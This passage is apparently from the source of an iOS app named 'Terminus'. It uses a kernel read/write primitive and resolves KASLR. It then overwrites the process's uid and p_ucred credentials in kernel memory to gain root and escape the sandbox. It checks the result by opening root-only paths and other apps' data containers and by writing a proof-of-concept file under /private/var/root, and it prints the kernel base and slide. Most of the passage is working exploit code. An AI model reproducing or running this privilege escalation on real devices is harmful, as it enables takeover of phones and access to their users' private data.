            if (ls == KRWStatusOK) {
                uint64_t cv = 0;
                if (KRead64(credTarget, &cv) && cv == kcred) {
                    sandboxOK = YES;
                    emit([NSString stringWithFormat:
                        @"p_ucred readback=%#llx (match); getuid()=%u geteuid()=%u",
                        cv, (unsigned)getuid(), (unsigned)geteuid()]);
                } else {
                    emit([NSString stringWithFormat:
                        @"p_ucred readback=%#llx (MISMATCH)", cv]);
                }
            } else {
                emit([NSString stringWithFormat:@"kmax64 p_ucred failed: %@",
                      krw_last_error()]);
            }
        } else {
            emit(@"write 2: sandbox label swap SKIPPED (no max-writable ordering; avoiding transient-zero on live pointers)");
        }

        emit(@"-- after --");
        emit([NSString stringWithFormat:@"getuid()=%u geteuid()=%u",
              (unsigned)getuid(), (unsigned)geteuid()]);
        emit(ProbeOpen(@"/private/var/root"));
        emit(ProbeDir(@"/private/var/mobile/Containers/Data/Application"));
        emit(ProbeOpen(@"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist"));
        emit(ProbeWrite(@"/private/var/root/terminus-root-poc.txt"));

        if (rootOK && !(canCredMax && sandboxOK)) {
            emit([NSString stringWithFormat:
                @"restore: write uid/ruid qword back to %#llx", uidq]);
            int rs = krw_kwritebuf(uidTarget, &uidq, sizeof(uidq));
            if (rs == KRWStatusOK) {
                emit([NSString stringWithFormat:
                    @"restored: getuid()=%u geteuid()=%u",
                    (unsigned)getuid(), (unsigned)geteuid()]);
            } else {
                emit([NSString stringWithFormat:@"restore failed: %@",
                      krw_last_error()]);
            }
        }

        emit([NSString stringWithFormat:@"SUMMARY root=%@ sandbox=%@",
              rootOK ? @"PASS" : @"NO", sandboxOK ? @"PASS" : @"NO"]);
        int finalStatus = (rootOK || sandboxOK) ? KRWStatusOK
                                                : KRWStatusVerificationFailed;
        done(finalStatus);
    });
}

- (void)run
{
    if (self.running) return;
    self.running = YES;
    self.runButton.enabled = NO;
    self.output.text = self.headerText;
    [self resetLogFile];
    [self.runButton setTitle:@"INITIALIZING" forState:UIControlStateNormal];
    [self appendStage:@"1/2  Initialize"];
    [self append:@"Resolving KASLR and preparing the kernel primitive."];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
        BOOL kaslrOnly = [arguments containsObject:@"--kaslr-only"];
        BOOL standardProofDuringInit =
            [arguments containsObject:@"--krw-proof"];
        BOOL bulkProofDuringInit =
            [arguments containsObject:@"--fast-bulk-rw-proof"];
        BOOL proofDuringInit = standardProofDuringInit || bulkProofDuringInit;
        krw_log_block_t logger = ^(NSString *line) {
            [self appendLog:line];
        };
        int status = krw_is_ready() ? KRWStatusOK : krw_init(logger);

        if (status == KRWStatusSlideStaged) {
            if (kaslrOnly) {
                [self appendStage:@"PASS"];
                [self append:@"KASLR slide resolved and cached for this boot."];
                [self finish:KRWStatusOK];
                return;
            }
            [self append:@"KASLR slide cached. Continuing initialization."];
            status = krw_init(logger);
        }
        if (status != KRWStatusOK) {
            [self appendStage:@"FAIL"];
            [self append:krw_last_error() ?: @"Initialization failed."];
            [self finish:status];
            return;
        }

        NSString *machine = [SystemValue("hw.machine") lowercaseString];
        NSString *build = SystemValue("kern.osversion");
        // A zero read guard is reported only after this session has opened
        // its socket carrier and stopped ANE. Select its cleanup path from
        // that live state rather than from a fixed device name.
        KRWInfo sessionInfo = krw_info();
        BOOL stableSocket = sessionInfo.primitiveReadSize == sizeof(uint64_t) &&
            sessionInfo.sourceGuardSize == 0;
        NSString *suite = @"kernel I/O conformance";
        if (stableSocket) {
            suite = @"stable socket regression";
        } else if (bulkProofDuringInit) {
            suite = @"bulk regression";
        } else if ([machine isEqualToString:@"iphone19,4"] &&
                   [build isEqualToString:@"24A94425"]) {
            suite = @"libkrw conformance";
        }
        if (stableSocket || !proofDuringInit) {
            [self setRunTitle:@"TESTING"];
            [self appendStage:[NSString stringWithFormat:@"2/2  %@", suite]];
            [self append:stableSocket ?
                @"Checking a kernel read, write, restore, and 128 socket reads." :
                @"Verifying read, write, allocation and exact restore."];
            status = krw_run_probe();
            if (status != KRWStatusOK) {
                NSString *proofError = [krw_last_error() copy];
                if (stableSocket) {
                    int closeStatus = krw_deinit();
                    if (closeStatus != KRWStatusOK) {
                        [self append:[NSString stringWithFormat:
                            @"Cleanup failed: %@", krw_last_error()]];
                    }
                }
                [self appendStage:@"FAIL"];
                [self append:proofError ?: @"Conformance failed."];
                [self finish:status];
                return;
            }
        }

        KRWInfo info = krw_info();
        if (stableSocket) {
            status = krw_deinit();
            if (status != KRWStatusOK) {
                [self appendStage:@"FAIL"];
                [self append:[NSString stringWithFormat:
                    @"Socket cleanup failed: %@", krw_last_error()]];
                [self finish:status];
                return;
            }
        }
        [self appendStage:@"PASS"];
        [self append:[NSString stringWithFormat:@"%@ passed.", suite]];
        [self append:[NSString stringWithFormat:
            @"Kernel base: %#llx\nKernel slide: %#llx\nCapabilities: %#llx",
            info.kernelBase, info.kernelSlide, info.capabilities]];
        [self finish:KRWStatusOK];
    });
}

@end


@interface TerminusSceneDelegate : UIResponder <UIWindowSceneDelegate>
@property(nonatomic) UIWindow *window;
@end

@implementation TerminusSceneDelegate

- (void)scene:(UIScene *)scene
    willConnectToSession:(UISceneSession *)session
                 options:(UISceneConnectionOptions *)options
{
    (void)session;
    (void)options;
    if (![scene isKindOfClass:UIWindowScene.class]) return;

    self.window = [[UIWindow alloc] initWithWindowScene:(UIWindowScene *)scene];
    self.window.rootViewController = [TerminusViewController new];
    [self.window makeKeyAndVisible];
}

@end


@interface TerminusAppDelegate : UIResponder <UIApplicationDelegate>
@end

@implementation TerminusAppDelegate

- (BOOL)application:(UIApplication *)application
    didFinishLaunchingWithOptions:(NSDictionary *)options
{
    (void)options;
    application.idleTimerDisabled = YES;
    return YES;
}

@end


int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
            NSStringFromClass(TerminusAppDelegate.class));
    }
}
